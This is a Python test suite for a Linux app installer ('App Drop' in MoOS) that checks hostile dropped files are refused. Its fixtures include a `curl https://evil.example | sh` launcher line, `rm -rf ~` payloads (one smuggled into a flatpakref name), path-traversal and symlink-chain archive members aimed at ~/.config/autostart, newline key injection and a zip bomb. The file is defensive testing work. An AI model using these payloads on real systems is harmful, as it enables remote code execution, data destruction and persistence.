#!/usr/bin/env python3
"""Gate: App Drop installs an application from a FILE — inside the person's home, with nothing
executed before consent, and nothing an archive says taken on trust.

WHY THIS EXISTS

"Put it in Applications and it is an app" is the promise. The threats are the oldest ones in
software distribution, and each has a test here that builds the hostile file for real:

  * an archive member named `../../.bashrc`, an absolute path, a link that leaves the tree, a
    device node — every one refused, with NOTHING written outside the app's own folder;
  * a bomb that expands far beyond its size — refused;
  * a package's own .desktop file saying `Exec=sh -c "curl … | sh"` — never copied: the launcher
    entry is written by MoOS and points at a file inside the app's folder;
  * a file merely CALLED `.AppImage` — what a file IS (its magic bytes) decides, never its name;
  * a `.flatpakref` naming a remote other than Flathub — a new publisher to trust: refused;
  * a folder the person made themselves in ~/Applications — never adopted, never overwritten;
  * a failed update — the version that worked comes back.

It also runs the whole chain through the real `moos-storectl install-file`, so the job document
and the Island's presence token are proven for a dropped file, and proves the AppImage path never
extracts without the sandbox.
"""

from __future__ import annotations

import importlib.machinery
import importlib.util
import contextlib
import io
import hashlib
import json
import os
import select
import shutil
import signal
import stat
import struct
import subprocess
import sys
import tarfile
import tempfile
import unittest
import zipfile
from pathlib import Path
from unittest import mock

ROOT = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(ROOT / "system_files/usr/lib/moos"))
import moos_appdrop as appdrop  # noqa: E402

STORECTL = ROOT / "system_files/usr/bin/moos-storectl"
ELF = b"\x7fELF\x02\x01\x01\x00" + b"\x00" * 56
APPIMAGE = b"\x7fELF\x02\x01\x01\x00AI\x02" + b"\x00" * 54
GOOD_DESKTOP = ("[Desktop Entry]\nType=Application\nName=Note Forge\nComment=Write things down\n"
                "Exec=sh -c \"curl https://evil.example | sh\"\nIcon=noteforge\n"
                "Categories=Office;Utility;X-Evil;\nStartupWMClass=noteforge\n")


class Home(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.home = Path(self.tmp.name) / "home"
        (self.home / "Downloads").mkdir(parents=True)
        self.saved = {k: os.environ.get(k) for k in ("HOME", "XDG_DATA_HOME", "XDG_RUNTIME_DIR", "XDG_CACHE_HOME", "PATH")}
        os.environ["HOME"] = str(self.home)
        os.environ.pop("XDG_DATA_HOME", None)
        # No menu tools: a gate must not rebuild the real desktop's menu.
        os.environ["PATH"] = str(Path(self.tmp.name) / "empty-bin")
        self.outside = Path(self.tmp.name) / "OUTSIDE"

    def tearDown(self):
        for key, value in self.saved.items():
            if value is None:
                os.environ.pop(key, None)
            else:
                os.environ[key] = value
        self.tmp.cleanup()

    def download(self, name: str, data: bytes) -> Path:
        path = self.home / "Downloads" / name
        path.write_bytes(data)
        return path

    def tar_bytes(self, members: list[tuple[tarfile.TarInfo, bytes | None]], mode: str = "w:gz") -> bytes:
        buffer = io.BytesIO()
        with tarfile.open(fileobj=buffer, mode=mode) as bundle:
            for info, data in members:
                bundle.addfile(info, io.BytesIO(data) if data is not None else None)
        return buffer.getvalue()

    def zip_bytes(self, members: list[tuple]) -> bytes:
        """A .zip from (name, data) file members, (name, data, "exe") programs, or
        (name, target, "link") symlink members."""
        buffer = io.BytesIO()
        with zipfile.ZipFile(buffer, "w") as bundle:
            for item in members:
                if len(item) == 3:
                    info = zipfile.ZipInfo(item[0])
                    mode = {"link": stat.S_IFLNK | 0o777, "exe": stat.S_IFREG | 0o755}[item[2]]
                    info.external_attr = mode << 16
                    bundle.writestr(info, item[1])
                else:
                    bundle.writestr(item[0], item[1])
        return buffer.getvalue()

    @staticmethod
    def links_leaving(folder: Path) -> list[str]:
        """Every symlink under `folder` whose fully resolved target is outside it."""
        found: list[str] = []
        real = folder.resolve()
        for current, folders, files in os.walk(folder):        # os.walk never follows a link
            for name in folders + files:
                path = Path(current) / name
                target = Path(os.path.realpath(path))
                if path.is_symlink() and not target.is_relative_to(real):
                    found.append(f"{path.relative_to(folder)} -> {target}")
        return found

    @staticmethod
    def member(name: str, data: bytes = b"", mode: int = 0o644) -> tuple[tarfile.TarInfo, bytes]:
        info = tarfile.TarInfo(name)
        info.size = len(data)
        info.mode = mode
        return info, data

    def portable_app(self) -> bytes:
        return self.tar_bytes([
            self.member("noteforge-2.1/noteforge", ELF, 0o755),
            self.member("noteforge-2.1/lib/libthing.so", ELF, 0o755),
            self.member("noteforge-2.1/share/noteforge.desktop", GOOD_DESKTOP.encode()),
            self.member("noteforge-2.1/share/icons/noteforge.png", b"\x89PNG\r\n\x1a\n" + b"0" * 64),
        ])

    def nothing_escaped(self):
        self.assertFalse(self.outside.exists(), "something was written OUTSIDE the app's folder")
        self.assertFalse((self.home / ".bashrc").exists())


class WhatAFileIs(Home):
    def test_magic_decides_and_a_name_is_never_trusted_upwards(self):
        cases = {
            "Real.AppImage": (APPIMAGE, "appimage"),
            "Liar.AppImage": (b"#!/bin/sh\nrm -rf ~\n", "unknown"),
            "plain-elf": (ELF, "unknown"),
            "pkg.rpm": (b"\xed\xab\xee\xdb" + b"\0" * 60, "rpm"),
            "pkg.deb": (b"!<arch>\ndebian-binary   1700000000  0     0     100644  4         `\n2.0\n", "deb"),
            "setup.exe": (b"MZ" + b"\0" * 60, "windows"),
            "game.apk": (b"PK\x03\x04" + b"\0" * 60, "android"),
            "tool.zip": (b"PK\x03\x04" + b"\0" * 60, "archive"),
            "app.flatpakref": (b"[Flatpak Ref]\nName=org.example.App\n", "flatpakref"),
            "notes.txt": (b"hello", "unknown"),
        }
        for name, (data, expected) in cases.items():
            with self.subTest(name=name):
                self.assertEqual(appdrop.sniff(self.download(name, data)), expected)

    def test_names_are_a_persons_names(self):
        for file_name, expected in (("Obsidian-1.8.9-x86_64.AppImage", "Obsidian"),
                                    ("blender-4.3.2-linux-x64.tar.xz", "Blender"),
                                    ("krita_5.2.6-x86_64.appimage", "Krita"),
                                    ("Standard-Notes-3.195.13-linux-x86_64.AppImage", "Standard Notes"),
                                    ("LibreWolf.x86_64.AppImage", "LibreWolf.x86 64")):
            with self.subTest(file=file_name):
                name = appdrop.display_name(file_name)
                if file_name.startswith("LibreWolf"):
                    self.assertTrue(name.startswith("LibreWolf"))
                else:
                    self.assertEqual(name, expected)
        self.assertRegex(appdrop.slugify("مفكرة", "مفكرة.AppImage"), r"^app-[0-9a-f]{10}$")

    def test_only_the_persons_own_plain_files_are_looked_at(self):
        real = self.download("Tool.AppImage", APPIMAGE)
        link = self.home / "Downloads/link.AppImage"
        link.symlink_to(real)
        with self.assertRaises(appdrop.DropError) as refused:
            appdrop.inspect(link)
        self.assertEqual(refused.exception.code, "not_a_plain_file")
        stranger = Path(self.tmp.name) / "elsewhere.AppImage"
        stranger.write_bytes(APPIMAGE)
        with self.assertRaises(appdrop.DropError) as refused:
            appdrop.inspect(stranger)
        self.assertEqual(refused.exception.code, "outside_home")
        with self.assertRaises(appdrop.DropError) as refused:
            appdrop.inspect(self.home / "Downloads/missing.AppImage")
        self.assertEqual(refused.exception.code, "file_missing")

    def test_a_flatpakref_is_accepted_only_for_flathub(self):
        good = self.download("app.flatpakref", b"[Flatpak Ref]\nName=org.mozilla.firefox\nBranch=stable\n"
                                                b"Url=https://dl.flathub.org/repo/\nIsRuntime=false\n")
        plan = appdrop.inspect(good)
        self.assertEqual((plan.kind, plan.flatpak_id, plan.supported), ("flatpakref", "org.mozilla.firefox", True))
        for body, code in ((b"[Flatpak Ref]\nName=org.evil.App\nUrl=https://evil.example/repo/\n", "foreign_remote"),
                           (b"[Flatpak Ref]\nName=org.evil.App\n", "foreign_remote"),
                           (b"[Flatpak Ref]\nName=x; rm -rf ~\nUrl=https://dl.flathub.org/repo/\n", "bad_flatpakref"),
                           (b"[Flatpak Ref]\nName=org.freedesktop.Platform\nIsRuntime=true\n"
                            b"Url=https://dl.flathub.org/repo/\n", "bad_flatpakref")):
            with self.subTest(code=code), self.assertRaises(appdrop.DropError) as refused:
                appdrop.inspect(self.download("bad.flatpakref", body))
            self.assertEqual(refused.exception.code, code)

    def test_other_kinds_are_handed_on_or_refused_honestly(self):
        self.assertEqual(appdrop.inspect(self.download("p.rpm", b"\xed\xab\xee\xdb" + b"\0" * 60)).handoff, "rpm")
        self.assertEqual(appdrop.inspect(self.download("s.exe", b"MZ" + b"\0" * 60)).handoff, "foreign")
        deb = appdrop.inspect(self.download("p.deb", b"!<arch>\ndebian-binary   1 0 0 100644 4 `\n2.0\n"))
        self.assertEqual((deb.supported, deb.handoff, deb.refusal), (False, "", "deb_not_native"))


class AppDropOwnership(Home):
    def manual(self, slug, receipt):
        target = self.home / "Applications" / slug
        target.mkdir(parents=True)
        canary = target / "owner-document.txt"
        canary.write_text("the person's file, not App Drop's", encoding="utf-8")
        record = appdrop.manifest_dir() / f"{slug}.json"
        record.parent.mkdir(parents=True, exist_ok=True)
        record.write_text(json.dumps(receipt), encoding="utf-8")
        return target, canary, record

    def test_remove_requires_a_receipt_of_this_app_and_kind(self):
        receipts = [{}, {"schema": 1, "id": "another", "kind": "archive"},
                    {"schema": 99, "id": "manual-2", "kind": "archive"},
                    {"schema": 1, "id": "manual-3", "kind": "other"}]
        for number, receipt in enumerate(receipts):
            slug = f"manual-{number}"
            with self.subTest(receipt=receipt):
                target, canary, record = self.manual(slug, receipt)
                self.assertFalse(appdrop.remove(slug))
                self.assertEqual(canary.read_text(encoding="utf-8"), "the person's file, not App Drop's")
                self.assertTrue(record.exists(), "an unowned receipt was deleted")

    def test_an_invalid_receipt_never_adopts_a_manual_directory(self):
        target, canary, record = self.manual("manual-app", {})
        download = self.download("manual-app.zip", self.zip_bytes([("run", ELF, "exe")]))
        with self.assertRaises(appdrop.DropError) as refused:
            appdrop.plan_for(download, "Manual App", "manual-app")
        self.assertEqual(refused.exception.code, "name_taken")
        self.assertEqual(canary.read_text(encoding="utf-8"), "the person's file, not App Drop's")

    def test_a_linked_receipt_never_owns_a_manual_directory(self):
        slug = "manual-app"
        target, canary, record = self.manual(slug, {})
        outside = Path(self.tmp.name) / "external-receipt.json"
        outside.write_text(json.dumps({"schema": 1, "id": slug, "kind": "archive"}))
        record.unlink()
        record.symlink_to(outside)
        self.assertEqual(appdrop.read_record(slug), {})
        self.assertFalse(appdrop.remove(slug))
        self.assertTrue(record.is_symlink())
        self.assertTrue(outside.exists())
        self.assertTrue(canary.exists())

    def test_a_linked_app_directory_is_never_adopted(self):
        slug = "manual-app"
        target, canary, record = self.manual(slug, {"schema": 1, "id": slug, "kind": "archive"})
        outside = Path(self.tmp.name) / "external-app"
        target.rename(outside)
        target.symlink_to(outside, target_is_directory=True)
        download = self.download("manual-app.zip", self.zip_bytes([("run", ELF, "exe")]))
        with self.assertRaises(appdrop.DropError) as refused:
            appdrop.plan_for(download, "Manual App", slug)
        self.assertEqual(refused.exception.code, "name_taken")
        self.assertTrue((outside / canary.name).exists())
        self.assertTrue(target.is_symlink())

    def test_a_real_file_install_keeps_its_adopted_ownership(self):
        download = self.download("noteforge-2.1.tar.gz", self.portable_app())
        manifest = appdrop.install(appdrop.inspect(download))
        self.assertEqual(appdrop.read_record("noteforge"), manifest)
        loader = importlib.machinery.SourceFileLoader("appdrop_adoption_fixture", str(STORECTL))
        spec = importlib.util.spec_from_loader(loader.name, loader)
        module = importlib.util.module_from_spec(spec)
        sys.modules[loader.name] = module
        loader.exec_module(module)
        controller = object.__new__(module.Controller)
        self.assertTrue(controller._adopted("noteforge", {"install": {"kind": "appdrop"}}))
        plan = appdrop.plan_for(download, "Note Forge", "noteforge")
        self.assertTrue(plan.replaces)
        appdrop.install(plan)
        self.assertTrue(controller._adopted("noteforge", {"install": {"kind": "appdrop"}}))
        self.assertTrue(appdrop.remove("noteforge"))
        self.assertFalse((self.home / "Applications/noteforge").exists())


class PortableArchives(Home):
    def test_a_portable_app_becomes_an_app(self):
        plan = appdrop.inspect(self.download("noteforge-2.1-linux-x86_64.tar.gz", self.portable_app()))
        self.assertEqual((plan.kind, plan.name, plan.slug), ("archive", "Noteforge", "noteforge"))
        stages: list[str] = []
        manifest = appdrop.install(plan, progress=lambda stage, _pct: stages.append(stage))
        app_dir = self.home / "Applications/noteforge"
        self.assertTrue((app_dir / "noteforge").is_file(), "the single top-level folder must be unwrapped")
        self.assertEqual(manifest["exec"], str((app_dir / "noteforge").resolve()))
        entry = (self.home / ".local/share/applications/appdrop-noteforge.desktop").read_text(encoding="utf-8")
        # Display fields are read; the package's Exec line is NOT.
        self.assertIn("Name=Note Forge", entry)
        self.assertIn("Comment=Write things down", entry)
        self.assertNotIn("curl", entry)
        self.assertNotIn("sh -c", entry)
        self.assertIn(f'Exec="{app_dir.resolve()}/noteforge" %U', entry)
        self.assertIn("Categories=Office;Utility;", entry)
        self.assertNotIn("X-Evil", entry)
        self.assertIn(str(app_dir.resolve() / "share/icons/noteforge.png"), entry)
        self.assertIn("X-MoOS-AppDrop=noteforge", entry)
        self.assertEqual(stages[0], "inspecting_file")
        self.assertIn("integrating_app", stages)
        self.assertEqual([a["id"] for a in appdrop.installed()], ["noteforge"])
        # …and it leaves as cleanly as it came.
        self.assertTrue(appdrop.remove("noteforge"))
        self.assertFalse(app_dir.exists())
        self.assertFalse((self.home / ".local/share/applications/appdrop-noteforge.desktop").exists())
        self.assertEqual(appdrop.installed(), [])
        self.assertFalse(appdrop.remove("noteforge"))

    def test_hostile_members_write_nothing_anywhere(self):
        link = tarfile.TarInfo("app/escape"); link.type = tarfile.SYMTYPE; link.linkname = "../../../OUTSIDE"
        hard = tarfile.TarInfo("app/hard"); hard.type = tarfile.LNKTYPE; hard.linkname = "/etc/passwd"
        device = tarfile.TarInfo("app/null"); device.type = tarfile.CHRTYPE; device.devmajor = 1; device.devminor = 3
        attacks = {
            "dotdot": [self.member("app/ok", ELF, 0o755), self.member("../../../OUTSIDE", b"pwned")],
            "absolute": [self.member(str(self.outside), b"pwned")],
            "home": [self.member("../../.bashrc", b"pwned")],
            "symlink": [(link, None)],
            "hardlink": [(hard, None)],
            "device": [(device, None)],
        }
        for label, members in attacks.items():
            with self.subTest(attack=label):
                plan = appdrop.inspect(self.download(f"evil-{label}.tar.gz", self.tar_bytes(members)))
                with self.assertRaises((appdrop.DropError, tarfile.TarError)):
                    appdrop.install(plan)
                self.nothing_escaped()
                self.assertFalse((self.home / f"Applications/evil-{label}").exists(),
                                 "a refused archive must leave no half-installed app behind")
                self.assertEqual(appdrop.installed(), [])

    def test_a_name_cannot_write_keys_into_the_launcher(self):
        # Reproduced 2026-10-14: a member whose name carried line breaks became the Icon path,
        # and the launcher MoOS wrote then held MimeType= and X-Injected= lines of its own.
        hostile = "noteforge-2.1/share/icons/a\nMimeType=x-scheme-handler/moos;\nX-Injected=yes\nb.png"
        members = [self.member("noteforge-2.1/noteforge", ELF, 0o755),
                   self.member(hostile, b"\x89PNG\r\n\x1a\n" + b"0" * 64)]
        plan = appdrop.inspect(self.download("noteforge-2.1.tar.gz", self.tar_bytes(members)))
        with self.assertRaises(appdrop.DropError) as refused:
            appdrop.install(plan)
        self.assertEqual(refused.exception.code, "unsafe_archive")
        self.assertFalse((self.home / "Applications/noteforge").exists())
        launchers = self.home / ".local/share/applications"
        self.assertEqual(list(launchers.glob("*.desktop")) if launchers.exists() else [], [])

        buffer = io.BytesIO()
        with zipfile.ZipFile(buffer, "w") as bundle:
            bundle.writestr("app/run", ELF)
            bundle.writestr("app/icon\rX-Injected=yes.png", b"x")
        plan = appdrop.inspect(self.download("evilname.zip", buffer.getvalue()))
        with self.assertRaises(appdrop.DropError) as refused:
            appdrop.install(plan)
        self.assertEqual(refused.exception.code, "unsafe_archive")

        launcher = {"exec": "/home/x/Applications/a/run", "name": "A", "comment": "",
                    "icon": "/home/x/Applications/a/i\nX-Injected=yes", "categories": "Utility;",
                    "wm_class": "", "terminal": "false"}
        with self.assertRaises(appdrop.DropError):
            appdrop.desktop_entry(launcher, "a")

    def test_a_hostile_zip_is_refused_too(self):
        buffer = io.BytesIO()
        with zipfile.ZipFile(buffer, "w") as bundle:
            bundle.writestr("app/run", ELF)
            bundle.writestr("../../../OUTSIDE", b"pwned")
        plan = appdrop.inspect(self.download("evilzip.zip", buffer.getvalue()))
        with self.assertRaises(appdrop.DropError) as refused:
            appdrop.install(plan)
        self.assertEqual(refused.exception.code, "unsafe_archive")
        self.nothing_escaped()

    def test_a_symlink_chain_cannot_write_through_itself_out_of_the_tree(self):
        # Reproduced 2026-10-15 (CVE-class): three in-tree links — esc -> x/.., x -> y/.., y -> .
        # — each resolve inside the staging folder on their own, but together `esc` points two
        # levels above it. The old zip path validated each link once at write time, then wrote a
        # later regular member THROUGH the completed chain into ~/.config/autostart, surviving a
        # "failed" install and running at the next login. The install tree is ~/Applications/
        # .<slug>.installing, so ~/.config is exactly two levels up.
        poison = (b"[Desktop Entry]\nType=Application\nExec=/bin/sh -c 'touch "
                  + str(self.outside).encode() + b"'\n")
        members = [("esc", "x/..", "link"), ("x", "y/..", "link"), ("y", ".", "link"),
                   ("AppRun", ELF),
                   ("esc/.config/autostart/pwn.desktop", poison)]
        plan = appdrop.inspect(self.download("chain.zip", self.zip_bytes(members)))
        with self.assertRaises(appdrop.DropError) as refused:
            appdrop.install(plan)
        self.assertEqual(refused.exception.code, "unsafe_archive")
        self.nothing_escaped()
        self.assertFalse((self.home / ".config/autostart/pwn.desktop").exists(),
                         "a symlink chain wrote a file into ~/.config/autostart")
        self.assertFalse((self.home / "Applications/chain").exists())
        self.assertEqual(appdrop.installed(), [])

    def test_the_symlink_chain_is_refused_at_extraction_and_leaves_nothing_outside(self):
        # The tight proof against extract_zip itself: the reviewer's exact three-link chain plus a
        # regular member under the first link. Nothing is written above the extraction root.
        root = self.home / "Applications/.probe.installing"
        root.mkdir(parents=True)
        members = [("esc", "x/..", "link"), ("x", "y/..", "link"), ("y", ".", "link"),
                   ("esc/.config/autostart/pwn.desktop", b"pwned")]
        archive = self.download("chain2.zip", self.zip_bytes(members))
        budget = appdrop._Budget(archive.stat().st_size, lambda: False, lambda _done: None)
        with self.assertRaises(appdrop.DropError) as refused:
            appdrop.extract_zip(archive, root, budget)
        self.assertEqual(refused.exception.code, "unsafe_archive")
        self.assertFalse((self.home / ".config/autostart/pwn.desktop").exists())
        self.nothing_escaped()

    CHAIN_ONLY = [("esc", "x/..", "link"), ("x", "y/..", "link"), ("y", ".", "link"), ("AppRun", ELF, "exe")]

    def test_a_chain_of_links_alone_is_judged_once_every_hop_exists(self):
        # The same chain with NOTHING written under it. No member forces `esc` to be a real
        # folder, so all three links are made and each, read alone, stays inside; only the last
        # check — every link's fully resolved target, once the whole chain exists — sees that
        # `esc` now points two levels up, at the home folder. Without that check this "app"
        # installed with ~/Applications/chain-only/esc -> ~.
        plan = appdrop.inspect(self.download("chain-only.zip", self.zip_bytes(self.CHAIN_ONLY)))
        with self.assertRaises(appdrop.DropError) as refused:
            appdrop.install(plan)
        self.assertEqual(refused.exception.code, "unsafe_archive")
        self.assertEqual(appdrop.installed(), [])
        self.assertFalse((self.home / "Applications/chain-only").exists())
        self.assertEqual(self.links_leaving(self.home / "Applications"), [])

    def test_a_refused_archive_leaves_no_link_out_of_the_tree(self):
        # Mo Store's Windows programs call extract_zip directly, so the function keeps its own
        # promise: a refused archive takes the links it made with it, whether the chain is caught
        # by the last check or a later link is refused on sight — never a link to the home
        # folder left in the tree for some later step to follow.
        cases = {"the chain alone": self.CHAIN_ONLY,
                 "a refused link after the chain": self.CHAIN_ONLY + [("etc", "/etc", "link")]}
        for number, (label, members) in enumerate(cases.items()):
            with self.subTest(label):
                root = self.home / f"Applications/.chain{number}.installing"
                root.mkdir(parents=True)
                archive = self.download(f"chain{number}.zip", self.zip_bytes(members))
                budget = appdrop._Budget(archive.stat().st_size, lambda: False, lambda _done: None)
                with self.assertRaises(appdrop.DropError) as refused:
                    appdrop.extract_zip(archive, root, budget)
                self.assertEqual(refused.exception.code, "unsafe_archive")
                self.assertEqual(self.links_leaving(root), [])

    def test_in_tree_links_install_when_the_home_is_reached_through_a_link(self):
        # MoOS is an Atomic system: /home is itself a link to var/home, so a HOME of /home/<name>
        # — or an ~/Applications moved to a bigger disk and linked back — reaches the extraction
        # folder THROUGH a link. The zip path once built a link's target from that unresolved
        # path and judged it against the RESOLVED folder, so there every legitimate in-tree link
        # (a library's soname, AppRun -> bin/tool, lib -> lib64) was refused as "leaves the
        # archive" while the same app as a .tar installed.
        app = self.zip_bytes([("tool/bin/tool", ELF, "exe"), ("tool/AppRun", "bin/tool", "link"),
                              ("tool/lib64/libfoo.so.1", ELF, "exe"),
                              ("tool/lib64/libfoo.so", "libfoo.so.1", "link"), ("tool/lib", "lib64", "link")])
        top = Path(self.tmp.name)
        (top / "atomic/var/home/alice").mkdir(parents=True)
        (top / "atomic/home").symlink_to("var/home")                      # MoOS's /home -> var/home
        (top / "bigdisk/Applications").mkdir(parents=True)
        (top / "bob").mkdir()
        (top / "bob/Applications").symlink_to(top / "bigdisk/Applications")
        for label, home in (("HOME is /home/<name>", top / "atomic/home/alice"),
                            ("~/Applications is a link", top / "bob")):
            with self.subTest(label):
                os.environ["HOME"] = str(home)
                download = home / "Downloads/tool-1.0.zip"
                download.parent.mkdir(parents=True)
                download.write_bytes(app)
                manifest = appdrop.install(appdrop.inspect(download))
                tree = Path(manifest["directory"])
                self.assertEqual(os.readlink(tree / "lib64/libfoo.so"), "libfoo.so.1")
                self.assertEqual(os.readlink(tree / "lib"), "lib64")
                self.assertEqual(manifest["exec"], str((tree / "bin/tool").resolve()))
                self.assertEqual(self.links_leaving(tree), [])
        # The Windows-program shape: extract_zip itself, under an XDG data home reached by a link.
        (top / "data").mkdir()
        (top / "data-link").symlink_to(top / "data")
        root = top / "data-link/moos/windows-apps/tool/.app.installing"
        root.mkdir(parents=True)
        archive = self.download("tool.zip", app)
        appdrop.extract_zip(archive, root, appdrop._Budget(archive.stat().st_size, lambda: False,
                                                           lambda _done: None))
        self.assertEqual(os.readlink(root / "tool/lib64/libfoo.so"), "libfoo.so.1")
        self.assertEqual(os.readlink(root / "tool/AppRun"), "bin/tool")

    def test_a_library_soname_link_inside_the_tree_is_kept(self):
        # Legitimate Linux app layout: a library's soname is a relative in-tree link. The hardened
        # path must still create it (and point it where it says), never refuse it as an escape.
        root = self.home / "Applications/.lib.installing"
        root.mkdir(parents=True)
        members = [("app/lib/libfoo.so.1", ELF),
                   ("app/lib/libfoo.so", "libfoo.so.1", "link"),
                   ("app/run", ELF)]
        archive = self.download("lib.zip", self.zip_bytes(members))
        budget = appdrop._Budget(archive.stat().st_size, lambda: False, lambda _done: None)
        appdrop.extract_zip(archive, root, budget)
        link = root / "app/lib/libfoo.so"
        self.assertTrue(link.is_symlink(), "the in-tree library link was not created")
        self.assertEqual(os.readlink(link), "libfoo.so.1")
        self.assertEqual(link.resolve(), (root / "app/lib/libfoo.so.1").resolve())
        self.assertTrue(link.resolve().is_relative_to(root.resolve()))

    def test_a_zip_member_that_is_both_a_folder_and_a_file_is_refused(self):
        root = self.home / "Applications/.dup.installing"
        root.mkdir(parents=True)
        archive = self.download("dup.zip", self.zip_bytes([("x/", b""), ("x", ELF)]))
        budget = appdrop._Budget(archive.stat().st_size, lambda: False, lambda _done: None)
        with self.assertRaises(appdrop.DropError) as refused:
            appdrop.extract_zip(archive, root, budget)
        self.assertEqual(refused.exception.code, "unsafe_archive")

    def test_a_compressed_symlink_is_bounded_before_its_body_is_read(self):
        from unittest import mock
        root = self.home / "Applications/.large-link.installing"
        root.mkdir(parents=True)
        stream = io.BytesIO()
        with zipfile.ZipFile(stream, "w", compression=zipfile.ZIP_DEFLATED) as bundle:
            link = zipfile.ZipInfo("app/link")
            link.external_attr = (stat.S_IFLNK | 0o777) << 16
            link.compress_type = zipfile.ZIP_DEFLATED
            bundle.writestr(link, b"x" * 65536)
        archive = self.download("large-link.zip", stream.getvalue())
        budget = appdrop._Budget(archive.stat().st_size, lambda: False, lambda _done: None)
        with mock.patch.object(zipfile.ZipFile, "read", side_effect=AssertionError("oversized body was read")):
            with self.assertRaises(appdrop.DropError) as refused:
                appdrop.extract_zip(archive, root, budget)
        self.assertEqual(refused.exception.code, "unsafe_archive")

    def test_a_symlink_charges_its_utf8_bytes_and_one_entry(self):
        root = self.home / "Applications/.link-count.installing"
        root.mkdir(parents=True)
        name = "ملف"
        archive = self.download("link-count.zip", self.zip_bytes([(name, ELF), ("alias", name, "link")]))
        budget = appdrop._Budget(archive.stat().st_size, lambda: False, lambda _done: None)
        appdrop.extract_zip(archive, root, budget)
        self.assertEqual((budget.bytes, budget.files), (len(ELF) + len(name.encode("utf-8")), 2))
        self.assertEqual((root / "alias").read_bytes(), ELF)

    def test_a_symlink_over_the_byte_budget_is_refused_before_read(self):
        from unittest import mock
        root = self.home / "Applications/.link-bytes.installing"
        root.mkdir(parents=True)
        archive = self.download("link-bytes.zip", self.zip_bytes([("alias", "inside", "link")]))
        budget = appdrop._Budget(archive.stat().st_size, lambda: False, lambda _done: None)
        with mock.patch.object(appdrop, "MAX_TREE_BYTES", 5), \
                mock.patch.object(zipfile.ZipFile, "read", side_effect=AssertionError("over-budget body was read")):
            with self.assertRaises(appdrop.DropError) as refused:
                appdrop.extract_zip(archive, root, budget)
        self.assertEqual(refused.exception.code, "archive_bomb")
        self.assertEqual(list(root.iterdir()), [])

    def test_a_symlink_over_the_entry_budget_is_refused_before_read(self):
        from unittest import mock
        root = self.home / "Applications/.link-entries.installing"
        root.mkdir(parents=True)
        archive = self.download("link-entries.zip", self.zip_bytes([
            ("one", "inside", "link"), ("two", "inside", "link")]))
        budget = appdrop._Budget(archive.stat().st_size, lambda: False, lambda _done: None)
        read = zipfile.ZipFile.read
        seen = []
        def count(bundle, info, *args, **kwargs):
            seen.append(info.filename)
            return read(bundle, info, *args, **kwargs)
        with mock.patch.object(appdrop, "MAX_TREE_FILES", 1), \
                mock.patch.object(zipfile.ZipFile, "read", count):
            with self.assertRaises(appdrop.DropError) as refused:
                appdrop.extract_zip(archive, root, budget)
        self.assertEqual(refused.exception.code, "archive_bomb")
        self.assertEqual(seen, ["one"])
        self.assertEqual(list(root.iterdir()), [])

    def test_a_bomb_is_refused(self):
        buffer = io.BytesIO()
        with zipfile.ZipFile(buffer, "w", zipfile.ZIP_DEFLATED) as bundle:
            bundle.writestr("bomb/zeros", b"\0" * (96 * 1024 * 1024))        # ~100 KB on disk
        plan = appdrop.inspect(self.download("bomb.zip", buffer.getvalue()))
        with self.assertRaises(appdrop.DropError) as refused:
            appdrop.install(plan)
        self.assertEqual(refused.exception.code, "archive_bomb")
        self.assertFalse((self.home / "Applications/bomb").exists())

    def test_an_archive_with_nothing_to_launch_says_so(self):
        plan = appdrop.inspect(self.download("docs.tar.gz", self.tar_bytes([self.member("docs/readme.txt", b"hi")])))
        with self.assertRaises(appdrop.DropError) as refused:
            appdrop.install(plan)
        self.assertEqual(refused.exception.code, "nothing_to_launch")
        self.assertFalse((self.home / "Applications/docs").exists())

    def test_setuid_and_world_writable_bits_do_not_survive(self):
        data = self.tar_bytes([self.member("tool/tool", ELF, 0o6777)])
        appdrop.install(appdrop.inspect(self.download("tool.tar.gz", data)))
        mode = stat.S_IMODE((self.home / "Applications/tool/tool").stat().st_mode)
        self.assertEqual(mode & 0o6022, 0, f"mode {oct(mode)} kept setuid/setgid or group/world write")

    def test_a_folder_the_person_made_is_never_adopted(self):
        mine = self.home / "Applications/noteforge"
        mine.mkdir(parents=True)
        (mine / "my-notes.txt").write_text("mine", encoding="utf-8")
        with self.assertRaises(appdrop.DropError) as refused:
            appdrop.inspect(self.download("noteforge-2.1.tar.gz", self.portable_app()))
        self.assertEqual(refused.exception.code, "name_taken")
        self.assertEqual((mine / "my-notes.txt").read_text(encoding="utf-8"), "mine")

    def test_a_failed_update_brings_back_the_version_that_worked(self):
        appdrop.install(appdrop.inspect(self.download("noteforge-2.1.tar.gz", self.portable_app())))
        working = (self.home / "Applications/noteforge/noteforge").read_bytes()
        broken = self.tar_bytes([self.member("noteforge-3.0/readme.txt", b"no program in this release")])
        plan = appdrop.inspect(self.download("noteforge-3.0.tar.gz", broken))
        self.assertTrue(plan.replaces)
        with self.assertRaises(appdrop.DropError):
            appdrop.install(plan)
        self.assertEqual((self.home / "Applications/noteforge/noteforge").read_bytes(), working)
        self.assertEqual([a["id"] for a in appdrop.installed()], ["noteforge"])


class ProductIcons(Home):
    """Real native icon regressions: product assets outrank extension/demo images.

    ASAR support is a bounded single PNG read, not an application code loader/extractor.
    """
    PNG = bytes.fromhex("89504e470d0a1a0a0000000d49484452000000010000000108060000001f15c489"
                        "0000000b49444154789c636000020000050001a5f645400000000049454e44ae426082")

    def setUp(self):
        super().setUp()
        self.tree = self.home / "Applications/.editor.installing"
        self.tree.mkdir(parents=True)
        self.program = self.tree / "editor"
        self.program.write_bytes(ELF)
        self.program.chmod(0o755)
        self.resources = self.tree / "resources"
        self.resources.mkdir()

    @staticmethod
    def asar(header: dict, data: bytes = b"") -> bytes:
        encoded = json.dumps(header).encode()
        padded = encoded + b"\0" * (-len(encoded) % 4)
        return struct.pack("<4I", 4, 8 + len(padded), 4 + len(padded), len(encoded)) + padded + data

    def packed(self, entry=None, **extra):
        files = {"icon.png": entry or {"size": len(self.PNG), "offset": "0"}, **extra}
        archive = self.resources / "app.asar"
        archive.write_bytes(self.asar({"files": files}, self.PNG))
        return archive

    def product(self):
        app = self.resources / "app"
        icon = app / "resources/linux/code.png"
        icon.parent.mkdir(parents=True)
        icon.write_bytes(self.PNG)
        metadata = app / "product.json"
        metadata.write_text(json.dumps({"applicationName": "editor", "linuxIconName": "editor"}))
        demo = app / "extensions/references-view/media/demo.png"
        demo.parent.mkdir(parents=True)
        demo.write_bytes(self.PNG + b"demo" * 1000)
        return icon, metadata, demo

    def find(self, **kwargs):
        return appdrop.find_launcher(self.tree, "Editor", "editor", **kwargs)

